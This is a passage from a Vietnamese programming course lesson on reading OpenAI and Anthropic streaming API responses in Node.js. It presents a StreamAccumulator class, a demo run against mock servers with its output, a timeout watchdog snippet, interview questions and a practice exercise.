  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">COMPLETED (safeToPersistAsFinal = true)</div><div class="lz-nsub">Đã nhận sự kiện kết thúc sạch (<code>finish_reason: 'stop' | 'tool_calls'</code> ở OpenAI, hoặc <code>message_stop</code> với <code>stop_reason: 'end_turn' | 'tool_use' | 'stop_sequence'</code> ở Anthropic) VÀ mọi tham số tool parse ra JSON sạch (<code>parseError === null</code>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">TRUNCATED_MAX_TOKENS</div><div class="lz-nsub">Nhận <code>finish_reason: 'length'</code> hoặc <code>stop_reason: 'max_tokens'</code>. Giao thức đóng sạch nhưng câu trả lời bị cắt vì chạm giới hạn token — cần cảnh báo hoặc cho bấm "Viết tiếp".</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">INCOMPLETE_STREAM</div><div class="lz-nsub">Vòng <code>for await</code> thoát ra mà <code>sawTerminal === false</code> (rớt kết nối giữa chừng hoặc Anthropic đóng trước <code>message_stop</code>). Không lưu thành câu trả lời hoàn chỉnh; gắn cờ lỗi/dang dở và ghi log chẩn đoán.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">GUARD_ABORTED</div><div class="lz-nsub">Chạm trần <code>maxChars</code> phía client (cả văn bản lẫn JSON tool) hoặc hết giờ chờ giữa hai chunk; lập tức gọi <code>abort()</code> cắt socket upstream để cứu RAM VPS và khỏi tốn token thừa.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">CONTENT_FILTERED / TOOL_JSON_INVALID</div><div class="lz-nsub">Nhà cung cấp dừng vì <code>finish_reason: 'content_filter'</code>, lý do dừng lạ, hoặc tham số tool ghép lại lỗi <code>JSON.parse()</code> (<code>parseError !== null</code>). Tuyệt đối không lưu là hoàn tất hay thực thi lời gọi tool hỏng.</div></div></div>
</div>

<h4>Demo 4 — Kiểm thử StreamAccumulator chuẩn production trên đủ 5 tình huống thật</h4>
<p>Chạy <code>chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code>. Cùng một lớp <code>StreamAccumulator</code> xử lý 5 kịch bản của <strong>Trợ lý LabFlow</strong>: (A) luồng chữ OpenAI bình thường, (B) luồng <code>tool_use</code> của Anthropic ghép 4 mảnh <code>input_json_delta</code> thành <code>{"phong":"B201","ca":"sang"}</code>, (C) bị cắt bởi <code>max_tokens</code>, (D) máy chủ cục bộ ngắt đột ngột sau 3 chunk không có sự kiện kết thúc, và (E) luồng chạy quá đà bị chốt <code>maxChars: 120</code> cắt kịp thời:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs
// Demo 4: Bộ ghép StreamAccumulator chuẩn production cho Trợ lý LabFlow xử lý đủ 5 tình huống:
//   Ca A: Luồng chữ OpenAI bình thường (đủ chữ + usage)
//   Ca B: Luồng tool_use của Anthropic (ghép an toàn các mảnh input_json_delta)
//   Ca C: Luồng bị cắt bởi max_tokens (finish_reason = 'length')
//   Ca D: Luồng đứt giữa chừng KHÔNG có sự kiện kết thúc (không finish_reason / không [DONE])
//   Ca E: Luồng chạy quá dài chạm trần maxChars phía client (bảo vệ RAM VPS)
import http from 'node:http';
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const CLEAN_FINISH_REASONS = new Set(['stop', 'tool_calls', 'end_turn', 'tool_use', 'stop_sequence']);

// Bộ ghép tái sử dụng, biến các mảnh stream thành bản ghi an toàn trước khi lưu CSDL
class StreamAccumulator {
  constructor({ maxChars = 4000 } = {}) {
    this.maxChars = maxChars;
    this.text = '';
    this.totalChars = 0; // tính cả delta văn bản lẫn mảnh rawJson tool vào trần maxChars
    this.toolBuffers = new Map(); // index -&gt; { id, name, rawJson }
    this.finishReason = null;
    this.sawTerminal = false;
    this.usage = { inputTokens: 0, outputTokens: 0 };
    this.chunks = 0;
    this.abortedReason = null;
  }

  _checkMaxChars(addLen) {
    if (this.totalChars + addLen &gt; this.maxChars) {
      this.abortedReason = &#96;MAX_CHARS_EXCEEDED(&#36;{this.maxChars})&#96;;
      throw new Error(this.abortedReason);
    }
    this.totalChars += addLen;
  }

  pushText(delta) {
    if (!delta) return;
    this.chunks++;
    this._checkMaxChars(delta.length);
    this.text += delta;
  }

  pushToolStart(index, { id, name }) {
    this.toolBuffers.set(index, { id, name, rawJson: '' });
  }

  pushToolJsonDelta(index, partialJson) {
    if (!partialJson) return;
    const entry = this.toolBuffers.get(index);
    if (!entry) return;
    this.chunks++;
    this._checkMaxChars(partialJson.length);
    entry.rawJson += partialJson;
  }

  setUsage({ inputTokens, outputTokens }) {
    if (typeof inputTokens === 'number') this.usage.inputTokens = inputTokens;
    if (typeof outputTokens === 'number') this.usage.outputTokens = outputTokens;
  }

  setFinishReason(reason) {
    if (reason) this.finishReason = reason;
  }

  markTerminal(reason) {
    if (reason) this.finishReason = reason;
    this.sawTerminal = true;
  }

  finalize() {
    const toolCalls = [];
    for (const [, entry] of this.toolBuffers.entries()) {
      let parsedArgs = null;
      let parseError = null;
      try {
        parsedArgs = JSON.parse(entry.rawJson || '{}');
      } catch (err) {
        parseError = err.message;
      }
      toolCalls.push({ id: entry.id, name: entry.name, rawJson: entry.rawJson, args: parsedArgs, parseError });
    }

    const hasToolParseError = toolCalls.some((t) =&gt; t.parseError !== null);
    let status;
    if (this.abortedReason) {
      status = 'GUARD_ABORTED';
    } else if (!this.sawTerminal) {
      status = 'INCOMPLETE_STREAM';
    } else if (this.finishReason === 'length' || this.finishReason === 'max_tokens') {
      status = 'TRUNCATED_MAX_TOKENS';
    } else if (this.finishReason === 'content_filter') {
      status = 'CONTENT_FILTERED';
    } else if (hasToolParseError) {
      status = 'TOOL_JSON_INVALID';
    } else if (CLEAN_FINISH_REASONS.has(this.finishReason)) {
      status = 'COMPLETED';
    } else {
      status = 'UNEXPECTED_FINISH';
    }

    return {
      status,
      safeToPersistAsFinal: status === 'COMPLETED',
      chunks: this.chunks,
      chars: this.text.length,
      totalChars: this.totalChars,
      finishReason: this.finishReason,
      usage: this.usage,
      textPreview: this.text.slice(0, 60),
      toolCalls,
      abortedReason: this.abortedReason,
    };
  }
}

async function consumeOpenAiStream(oa, params, { maxChars = 4000, signal } = {}) {
  const acc = new StreamAccumulator({ maxChars });
  const ac = new AbortController();
  if (signal) signal.addEventListener('abort', () =&gt; ac.abort(), { once: true });

  try {
    const stream = await oa.chat.completions.create(
      { ...params, stream: true, stream_options: { include_usage: true } },
      { signal: ac.signal }
    );
    for await (const chunk of stream) {
      const choice = chunk.choices[0];
      if (choice?.delta?.content) {
        acc.pushText(choice.delta.content);
      }
      if (choice?.finish_reason) {
        acc.markTerminal(choice.finish_reason);
      }
      if (chunk.usage) {
        acc.setUsage({
          inputTokens: chunk.usage.prompt_tokens,
          outputTokens: chunk.usage.completion_tokens,
        });
      }
    }
  } catch (err) {
    if (acc.abortedReason) {
      ac.abort(); // cắt ngay kết nối upstream khi vượt trần RAM
    } else {
      throw err;
    }
  }
  return acc.finalize();
}

async function consumeAnthropicStream(an, params, { maxChars = 4000, signal } = {}) {
  const acc = new StreamAccumulator({ maxChars });
  const ac = new AbortController();
  if (signal) signal.addEventListener('abort', () =&gt; ac.abort(), { once: true });

  try {
    const stream = await an.messages.create(
      { ...params, stream: true },
      { signal: ac.signal }
    );
    for await (const ev of stream) {
      if (ev.type === 'message_start') {
        acc.setUsage({ inputTokens: ev.message.usage.input_tokens });
      } else if (ev.type === 'content_block_start' &amp;&amp; ev.content_block.type === 'tool_use') {
        acc.pushToolStart(ev.index, { id: ev.content_block.id, name: ev.content_block.name });
      } else if (ev.type === 'content_block_delta') {
        if (ev.delta.type === 'text_delta') acc.pushText(ev.delta.text);
        if (ev.delta.type === 'input_json_delta') acc.pushToolJsonDelta(ev.index, ev.delta.partial_json);
      } else if (ev.type === 'message_delta') {
        acc.setUsage({ outputTokens: ev.usage.output_tokens });
        acc.setFinishReason(ev.delta.stop_reason);
      } else if (ev.type === 'message_stop') {
        acc.markTerminal();
      }
    }
  } catch (err) {
    if (acc.abortedReason) {
      ac.abort(); // cắt ngay kết nối upstream khi vượt trần RAM
    } else {
      throw err;
    }
  }
  return acc.finalize();
}

// 1. Máy chủ giả cho Ca A, C, E
const srvNormal = await batLlmGia({
  port: 18933,
  kichBan: {
    treMs: 2,
    traLoi: (msgs) =&gt; {
      const q = msgs.at(-1)?.content ?? '';
      if (q.includes('DAI')) {
        return 'Cảnh báo chạy quá giới hạn bộ nhớ: '.repeat(30);
      }
      return 'Phòng B201 mở cửa từ 07:30 đến 21:00 và có 15 bộ kit ESP32 cho sinh viên SWP391.';
    },
  },
});

// 2. Máy chủ giả cho Ca B (luồng gọi tool kiểu Anthropic)
const srvTool = await batLlmGia({
  port: 18934,
  kichBan: {
    treMs: 2,
    goiTool: () =&gt; ({ name: 'tra_phong', input: { phong: 'B201', ca: 'sang' } }),
  },
});

// 3. Máy chủ cục bộ cho Ca D: ngắt đột ngột sau 3 chunk KHÔNG gửi finish_reason hay [DONE]
const srvBroken = http.createServer(async (req, res) =&gt; {
  for await (const _ of req) { /* đọc hết body */ }
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const parts = ['Phòng ', 'B201 ', 'đang '];
  for (const p of parts) {
    res.write(
      &#96;data: &#36;{JSON.stringify({
        id: 'chatcmpl-broken',
        object: 'chat.completion.chunk',
        created: 1764600000,
        model: 'MODEL_CHAT',
        choices: [{ index: 0, delta: { content: p }, finish_reason: null }],
      })}&#92;n&#92;n&#96;
    );
    await new Promise((r) =&gt; setTimeout(r, 5));
  }
  // Đóng response HTTP đột ngột, KHÔNG gửi finish_reason và KHÔNG gửi data: [DONE]
  res.end();
});
await new Promise((r) =&gt; srvBroken.listen(18935, '127.0.0.1', r));

const oaNormal = new OpenAI({ baseURL: srvNormal.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const anTool = new Anthropic({ baseURL: srvTool.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });
const oaBroken = new OpenAI({ baseURL: 'http://127.0.0.1:18935/v1', apiKey: 'sk-demo', maxRetries: 0 });

try {
  const resA = await consumeOpenAiStream(oaNormal, {
    model: 'MODEL_CHAT',
    messages: [{ role: 'user', content: 'Giờ mở cửa B201?' }],
  });

  const resB = await consumeAnthropicStream(anTool, {
    model: 'MODEL_CHAT',
    max_tokens: 120,
    tools: [
      {
        name: 'tra_phong',
        description: 'Tra lịch trống của phòng lab',
        input_schema: {
          type: 'object',
          properties: { phong: { type: 'string' }, ca: { type: 'string' } },
          required: ['phong', 'ca'],
        },
      },
    ],
    messages: [{ role: 'user', content: 'Kiểm tra phòng B201 ca sáng' }],
  });

  const resC = await consumeOpenAiStream(oaNormal, {
    model: 'MODEL_CHAT',
    max_tokens: 8, // ép cắt ngắn để xuất hiện finish_reason = 'length'
    messages: [{ role: 'user', content: 'Giờ mở cửa B201?' }],
  });

  const resD = await consumeOpenAiStream(oaBroken, {
    model: 'MODEL_CHAT',
    messages: [{ role: 'user', content: 'Trạng thái B201?' }],
  });

  const resE = await consumeOpenAiStream(
    oaNormal,
    {
      model: 'MODEL_CHAT',
      messages: [{ role: 'user', content: 'Sinh chuoi DAI khong dung' }],
    },
    { maxChars: 120 }
  );

  console.log('=== KET QUA STREAM ACCUMULATOR TREN 5 TINH HUONG THAT ===');
  for (const [label, r] of [
    ['A. OpenAI Binh thuong ', resA],
    ['B. Anthropic ToolUse  ', resB],
    ['C. Cat boi max_tokens ', resC],
    ['D. Dut giua chung     ', resD],
    ['E. Vuot tran maxChars ', resE],
  ]) {
    console.log(
      &#96;&#36;{label} | status=&#36;{r.status.padEnd(20)} | saveFinal=&#36;{String(r.safeToPersistAsFinal).padEnd(5)} | finish=&#36;{String(r.finishReason).padEnd(8)} | chars=&#36;{String(r.chars).padStart(3)} | in/out=&#36;{r.usage.inputTokens}/&#36;{r.usage.outputTokens}&#96;
    );
    if (r.toolCalls.length &gt; 0) {
      console.log(&#96;   -&gt; toolCall reassembled: &#36;{r.toolCalls[0].name}(&#36;{JSON.stringify(r.toolCalls[0].args)})&#96;);
    }
    if (r.abortedReason) {
      console.log(&#96;   -&gt; guard triggered: &#36;{r.abortedReason}&#96;);
    }
  }
} finally {
  await srvNormal.dong();
  await srvTool.dong();
  await new Promise((r) =&gt; {
    srvBroken.closeAllConnections?.();
    srvBroken.close(() =&gt; r());
  });
}</code></pre>
<div class="out">=== KET QUA STREAM ACCUMULATOR TREN 5 TINH HUONG THAT ===
A. OpenAI Binh thuong  | status=COMPLETED            | saveFinal=true  | finish=stop     | chars= 80 | in/out=4/20
B. Anthropic ToolUse   | status=COMPLETED            | saveFinal=true  | finish=tool_use | chars=  0 | in/out=55/17
   -&gt; toolCall reassembled: tra_phong({"phong":"B201","ca":"sang"})
C. Cat boi max_tokens  | status=TRUNCATED_MAX_TOKENS | saveFinal=false | finish=length   | chars= 32 | in/out=4/8
D. Dut giua chung      | status=INCOMPLETE_STREAM    | saveFinal=false | finish=null     | chars= 16 | in/out=0/0
E. Vuot tran maxChars  | status=GUARD_ABORTED        | saveFinal=false | finish=null     | chars=119 | in/out=0/0
   -&gt; guard triggered: MAX_CHARS_EXCEEDED(120)</div>

<p>Đọc kỹ cả 5 dòng kết quả trên: Ca <code>D</code> chứng minh rằng dù vòng <code>for await</code> thoát êm không ném lỗi sau <code>16</code> ký tự, bộ ghép vẫn bắt được <code>sawTerminal === false</code> và trả về <code>INCOMPLETE_STREAM</code> kèm <code>saveFinal=false</code>! Ca <code>B</code> ghép trọn vẹn bốn mảnh <code>input_json_delta</code> (ba mảnh 8 ký tự và mảnh cuối 4 ký tự, tổng 28 ký tự) thành <code>{"phong":"B201","ca":"sang"}</code>, còn Ca <code>E</code> phanh gấp ở ký tự thứ <code>119</code> rồi ngắt kết nối upstream trước khi RAM phình to.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tưởng "vòng <code>for await</code> không văng lỗi" nghĩa là "model đã trả lời xong".</strong> Khi proxy hoặc cổng LLM đóng kết nối TCP gọn gàng (gói <code>FIN</code>) giữa chừng, Node.js chỉ đơn giản kết thúc vòng lặp mà không ném ngoại lệ. Thiếu cờ <code>sawTerminal</code> tường minh (<code>finish_reason</code> ở OpenAI; ghi nhận <code>stop_reason</code> ở <code>message_delta</code> và chỉ xác nhận xong khi gặp <code>message_stop</code> ở Anthropic), câu trả lời cụt ngủn sẽ âm thầm chui vào PostgreSQL và làm nhiễu mọi lượt hội thoại sau.</p></div>

<h3>5. Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT (chẳng hạn ở FPT Software) hoặc vận hành sản phẩm thật như cuongthai.com, mã đọc stream không bao giờ viết rải rác trong từng route handler. Đội backend chuyên nghiệp chuẩn hoá 5 nguyên tắc sau:</p>
<ul>
  <li><strong>Một hợp đồng sự kiện nội bộ duy nhất:</strong> Bọc SDK của từng nhà cung cấp sau một lớp adapter (lớp chuyển đổi) mỏng (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Bài 1.4</a>) phát ra đúng một định dạng nội bộ — ví dụ <code>{ type: 'text', text }</code>, <code>{ type: 'tool_call', id, name, args }</code>, <code>{ type: 'usage', inputTokens, outputTokens }</code>, <code>{ type: 'done', reason }</code>. Khi công ty đổi model theo bảng "việc → model" qua biến môi trường (như cuongthai.com đang làm), không phải sửa lại route SSE hay frontend.</li>
  <li><strong>Tách hai loại timeout, không dùng một con số tổng:</strong> Đặt timeout tổng 15 giây sẽ giết oan câu trả lời dài 30 giây đang chảy đều, còn đặt 120 giây lại bắt người dùng ngồi chờ 2 phút khi socket chết im. Code thực chiến đặt riêng <em>timeout kết nối / mẩu đầu tiên</em> và <strong>idle chunk timeout (hết giờ chờ giữa hai mẩu)</strong> — ví dụ quá 15 giây không có chunk mới thì huỷ.</li>
  <li><strong>Lưu trạng thái tin nhắn + usage thật:</strong> Cột <code>status</code> trong PostgreSQL phân biệt rõ <code>COMPLETED</code>, <code>TRUNCATED</code>, <code>ABORTED</code>, <code>FAILED</code> cùng <code>prompt_tokens</code> và <code>completion_tokens</code> thật từ cuối stream. Nếu stream đứt trước khi có khung usage, ghi cờ <code>usage_missing: true</code> kèm số ước lượng dự phòng để dashboard chi phí không bị mù.</li>
  <li><strong>Khoá API luôn nằm ở backend:</strong> Trình duyệt không bao giờ gọi thẳng API nhà cung cấp LLM; mọi luồng stream đi qua backend của bạn (Node/Express hoặc FastAPI — bạn sẽ học chuyển tiếp SSE ra trình duyệt ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a> và huỷ stream hai đầu ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>).</li>
  <li><strong>Giữ bộ test hồi quy cho bộ đọc stream:</strong> Trước khi nâng cấp SDK hay đổi cổng LLM, chạy lại bộ ví dụ cố định gồm câu tiếng Việt có dấu, ca bị cắt <code>max_tokens</code>, ca gọi tool và ca giả lập đứt luồng giữa chừng.</li>
</ul>

<p>Dưới đây là mẫu ghép cùng tư duy trên với khoá thật từ biến môi trường và đồng hồ canh <code>idleTimeoutMs</code> trên máy bạn <em>(đoạn này không chạy trong bài — cần khoá API thật ở biến môi trường <code>OPENAI_API_KEY</code>; hành vi đọc chunk và cắt <code>maxChars</code> tương đương đã chạy thật ở Demo 2 và Demo 4 phía trên)</em>:</p>
<pre><code class="language-javascript">// Đoạn mẫu chạy trên máy bạn (Node 22+) — nối nhà cung cấp thật qua process.env + idle chunk watchdog
// (Không chạy trực tiếp trong bài — cần đặt OPENAI_API_KEY thật trong môi trường của bạn)
import OpenAI from 'openai';

const openai = new OpenAI({
  apiKey: process.env.OPENAI_API_KEY,       // KHÔNG bao giờ hardcode hay đưa xuống frontend
  baseURL: process.env.LLM_BASE_URL,        // tuỳ chọn: địa chỉ cổng gateway của công ty
  maxRetries: 2,
});

export async function streamWithIdleWatchdog(messages, onDelta, { idleTimeoutMs = 15000, maxChars = 16000 } = {}) {
  const ac = new AbortController();
  let abortReason = null; // lưu lý do TRƯỚC khi gọi abort() vì SDK làm rơi lý do tuỳ chỉnh
  const triggerAbort = (reason) =&gt; {
    abortReason = reason;
    ac.abort();
  };
  let idleTimer = setTimeout(() =&gt; triggerAbort('IDLE_CHUNK_TIMEOUT'), idleTimeoutMs);

  let fullText = '';
  let finishReason = null;
  let usage = null;

  try {
    const stream = await openai.chat.completions.create(
      {
        model: process.env.LLM_MODEL_CHAT,  // cấu hình theo việc qua biến môi trường
        messages,
        stream: true,
        stream_options: { include_usage: true },
      },
      { signal: ac.signal }
    );

    for await (const chunk of stream) {
      clearTimeout(idleTimer);
      idleTimer = setTimeout(() =&gt; triggerAbort('IDLE_CHUNK_TIMEOUT'), idleTimeoutMs);

      const choice = chunk.choices[0];
      if (choice?.delta?.content) {
        if (fullText.length + choice.delta.content.length &gt; maxChars) {
          triggerAbort('MAX_CHARS_EXCEEDED');
          break;
        }
        fullText += choice.delta.content;
        onDelta(choice.delta.content);
      }
      if (choice?.finish_reason) finishReason = choice.finish_reason;
      if (chunk.usage) usage = chunk.usage;
    }
  } catch (err) {
    // Trước khi nhận header phản hồi, abort() ném OpenAI.APIUserAbortError (ở openai v5.23.2
    // err.name vẫn là 'Error', nên phải kiểm tra bằng instanceof thay vì err?.name!) hoặc AbortError;
    // sau khi đã nhận header, Stream.fromSSEResponse bắt AbortError và thoát for-await êm.
    const isAbort = err instanceof OpenAI.APIUserAbortError || err?.name === 'AbortError';
    if (!abortReason || !isAbort) throw err;
  } finally {
    clearTimeout(idleTimer);
  }

  return {
    fullText,
    finishReason,
    usage,
    abortReason,
    complete: !abortReason &amp;&amp; finishReason === 'stop',
  };
}</code></pre>
<div class="callout warn"><p><strong>Lưu ý cách SDK chính thức xử lý <code>AbortController</code>:</strong> Ở cả <code>openai</code> v5.23.2 lẫn <code>@anthropic-ai/sdk</code> v1.15.0, tầng nội bộ của SDK gọi <code>controller.abort()</code> không truyền lại lý do tuỳ chỉnh, và sau khi đã nhận header HTTP thì <code>Stream.fromSSEResponse</code> bắt <code>AbortError</code> rồi thoát vòng <code>for await</code> <em>êm ru không ném lỗi</em> (còn nếu huỷ <em>trước</em> khi có header thì SDK lại ném <code>APIUserAbortError</code>). Đồng thời lưu ý trong <code>openai</code> v5.23.2, <code>OpenAI.APIUserAbortError</code> không gán lại <code>this.name</code> (nên <code>err.name</code> vẫn là <code>'Error'</code>, khác với <code>@anthropic-ai/sdk</code> v1.15.0 có <code>err.name === 'APIUserAbortError'</code>). Vì vậy luôn lưu biến <code>abortReason</code> <em>trước</em> khi gọi <code>ac.abort()</code>, bắt lỗi huỷ trước header bằng <code>err instanceof OpenAI.APIUserAbortError</code> (hoặc <code>err instanceof Anthropic.APIUserAbortError</code>) / <code>err?.name === 'AbortError'</code> khi <code>abortReason !== null</code> và trả kèm <code>abortReason</code> để bên gọi phân biệt rạch ròi giữa hết giờ chờ / chạm trần ký tự với đứt mạng giữa chừng.</p></div>
<p><em>Lưu ý cho nhánh Python / FastAPI:</em> Nguyên tắc đọc khung SSE, ghép mảnh và kiểm tra sự kiện kết thúc hoàn toàn giống nhau khi bạn dùng <code>httpx</code> hoặc SDK Python — bạn sẽ thực hành <code>async generator</code> và <code>StreamingResponse</code> ở <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Bài 9.1</a> (và sẽ học sâu thêm ở khoá <a href="/courses/fastapi">FastAPI</a>).</p>

<h3>6. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher] "Khi thêm <code>stream: true</code> vào OpenAI Chat Completions, response HTTP thay đổi gì — và vì sao gọi <code>JSON.parse()</code> lên mọi dòng <code>data:</code> lại crash ở dòng cuối?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu:</em> Response đổi từ một thân <code>application/json</code> duy nhất sang luồng <code>text/event-stream</code> (SSE) đẩy từng chunk JSON chứa phần chữ mới sinh trong <code>choices[0].delta</code>. Ở cuối luồng, OpenAI gửi dấu hiệu kết thúc dạng chữ <code>data: [DONE]</code> không phải JSON (và nếu có <code>include_usage: true</code> thì ngay trước đó có một chunk <code>choices: []</code>), nên gọi thẳng <code>JSON.parse()</code> mà không kiểm tra <code>[DONE]</code> sẽ ném <code>SyntaxError</code>.</li>
      <li><em>Câu hỏi đào sâu "vì sao":</em> "Vì sao OpenAI chỉ gửi <code>delta</code> thay vì gửi cả đoạn văn đã sinh tính tới thời điểm đó?" — Vì gửi lại toàn bộ đoạn văn ở mỗi token sẽ làm băng thông mạng phình bậc hai O(N²), tốn hàng trăm kilobyte chỉ cho một đoạn trả lời ngắn.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Nhầm rằng streaming của LLM API chạy bằng WebSocket — thực tế cả OpenAI và Anthropic đều đẩy luồng một chiều qua HTTP SSE.</li>
    </ul>
  </li>
  <li><strong>[Fresher → 1 năm] "Luồng streaming của OpenAI Chat Completions và Anthropic Messages khác nhau điểm nào quan trọng nhất về định dạng event và cách báo <code>usage</code>?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu:</em> OpenAI chỉ gửi khung <code>data:</code> không đặt tên <code>event:</code>, đọc chữ ở <code>choices[0].delta.content</code>, kết thúc bằng <code>data: [DONE]</code>, và <em>không</em> trả <code>usage</code> nếu thiếu <code>stream_options: { include_usage: true }</code> (khi bật sẽ có thêm chunk <code>choices: []</code> mang <code>usage</code>). Anthropic dùng các sự kiện đặt tên rõ (<code>message_start</code> → <code>content_block_start</code> → <code>content_block_delta</code> → <code>content_block_stop</code> → <code>message_delta</code> → <code>message_stop</code> kèm <code>ping</code>) và tách usage làm 2 nơi: <code>input_tokens</code> ở <code>message_start</code>, <code>output_tokens</code> ở <code>message_delta</code>.</li>
      <li><em>Câu hỏi đào sâu "vì sao":</em> "Đã ước lượng token trước khi gửi rồi thì cần gì lấy <code>usage</code> trong stream?" — Công thức ước lượng lệch khá xa giữa các tokenizer (nhất là tiếng Việt có dấu) và không thấy được token suy luận ẩn hay token bọc thêm từ gateway; trần chi phí và đối soát tiền bắt buộc phải log usage thật trả về.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Tưởng Anthropic trả đủ cả input và output token ở <code>message_stop</code>, hoặc tưởng OpenAI mặc định trả <code>usage</code> khi bật <code>stream: true</code>.</li>
    </ul>
  </li>
  <li><strong>[1–2 năm] "Bạn tự viết bộ đọc SSE bằng <code>fetch</code> + <code>ReadableStream</code> trong Node.js. Lên production, câu tiếng Việt thỉnh thoảng hiện ký tự lỗi hoặc ném lỗi <code>JSON.parse</code> ngẫu nhiên. Do đâu và sửa thế nào?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu:</em> Gói tin TCP cắt theo ranh giới byte tuỳ ý chứ không cắt theo ký tự hay dòng mới. Thứ nhất, gọi <code>TextDecoder.decode(chunk)</code> thiếu <code>{ stream: true }</code> làm chữ tiếng Việt 3 byte bị chém đôi biến thành <code>U+FFFD</code>. Thứ hai, parse thẳng từng chunk làm gãy dòng JSON nằm vắt qua hai gói mạng. Cách sửa: gọi <code>decoder.decode(value, { stream: true })</code> (và xả cuối luồng bằng <code>decoder.decode()</code>), đồng thời giữ chuỗi <code>buffer</code> chuẩn hoá <code>&#92;r&#92;n</code> → <code>&#92;n</code>, chỉ cắt khung đủ <code>&#92;n&#92;n</code> và giữ phần dư cho lượt đọc sau.</li>
      <li><em>Câu hỏi đào sâu "vì sao":</em> "Vì sao chạy localhost với tiếng Anh lại không thấy lỗi?" — Trên localhost gói lặp vòng thường lớn và chữ ASCII chỉ 1 byte nên rất hiếm bị cắt ngang ký tự hay ngang dòng; qua mạng WAN/proxy thật gói tin bị phân mảnh mạnh hơn nhiều.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Đổ lỗi cho model sinh sai UTF-8 thay vì kiểm tra cờ <code>{ stream: true }</code> của <code>TextDecoder</code>.</li>
    </ul>
  </li>
  <li><strong>[3+ năm / Senior] "Luồng LLM upstream đóng kết nối gọn sau 180 token mà không gửi <code>finish_reason</code> hay <code>[DONE]</code>. Backend phát hiện thế nào, xử lý lưu CSDL/tính tiền ra sao, và chống luồng chạy quá đà làm tràn RAM VPS bằng cách nào?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu:</em> Dùng <code>StreamAccumulator</code> có cờ <code>sawTerminal</code>; nếu vòng <code>for await</code> kết thúc mà chưa thấy sự kiện kết thúc thì gắn trạng thái <code>INCOMPLETE_STREAM</code>, không lưu như câu trả lời hoàn chỉnh và ghi log kèm mã request + ngữ cảnh tải đồng thời. Về chi phí, ghi usage thật nếu có hoặc đánh dấu <code>usage_missing</code> kèm số ước lượng để đối soát. Chống tràn RAM và treo kết nối bằng 3 lớp: đồng hồ hết giờ chờ giữa hai chunk (idle chunk timeout), trần <code>maxChars</code> gọi <code>AbortController.abort()</code> cắt socket ngay, và trần <code>maxBufferBytes</code> cho bộ đệm dòng SSE.</li>
      <li><em>Câu hỏi đào sâu "vì sao":</em> "Sao không tự động retry lại toàn bộ câu hỏi khi luồng đứt ở token 180?" — Vì 180 token đầu đã hiện lên màn hình người dùng rồi; âm thầm gọi lại từ đầu sẽ in đè gấp đôi văn bản trên UI và tốn gấp đôi input token, trừ khi backend gửi sự kiện báo lỗi/reset rõ ràng cho frontend xử lý.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Chỉ bọc <code>try/catch</code> quanh <code>for await</code> (bỏ sót ca đóng TCP gọn giữa chừng) hoặc chỉ tin vào <code>max_tokens</code> gửi lên upstream để giới hạn bộ nhớ.</li>
    </ul>
  </li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li><strong>Soi khung SSE thô khi có tool calling:</strong> Sao chép <code>chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs</code>, thêm <code>goiTool: () =&gt; ({ name: 'tra_phong', input: { phong: 'B201', ca: 'sang' } })</code> vào trong <code>kichBan</code> (nếu không thêm, máy chủ giả mặc định chỉ sinh <code>input: {}</code> gọn trong 1 chunk duy nhất nên bạn sẽ không thấy cảnh cắt mảnh JSON!), rồi truyền mảng <code>tools</code> đúng định dạng từng nhà cung cấp (bạn sẽ học kỹ ở Chương 5):
      <ul>
        <li><em>Kiểu OpenAI</em> (bọc <code>name</code> &amp; <code>parameters</code> bên trong <code>function</code>): <code>tools: [{ type: 'function', function: { name: 'tra_phong', description: 'Tra lịch trống phòng lab', parameters: { type: 'object', properties: { phong: { type: 'string' }, ca: { type: 'string' } }, required: ['phong', 'ca'] } } }]</code></li>
        <li><em>Kiểu Anthropic</em> (<code>name</code> &amp; <code>input_schema</code> nằm ngay cấp ngoài): <code>tools: [{ name: 'tra_phong', description: 'Tra lịch trống phòng lab', input_schema: { type: 'object', properties: { phong: { type: 'string' }, ca: { type: 'string' } }, required: ['phong', 'ca'] } }]</code></li>
      </ul>
      Quan sát cách OpenAI chỉ gửi <code>tc.id</code> và <code>tc.function.name</code> ở chunk <code>delta.tool_calls</code> đầu tiên của <code>tc.index: 0</code> rồi cắt tiếp <code>tc.function.arguments</code> qua các chunk sau, còn Anthropic gửi <code>content_block_start</code> (<code>type: "tool_use"</code>) rồi bốn mảnh <code>input_json_delta</code>.</li>
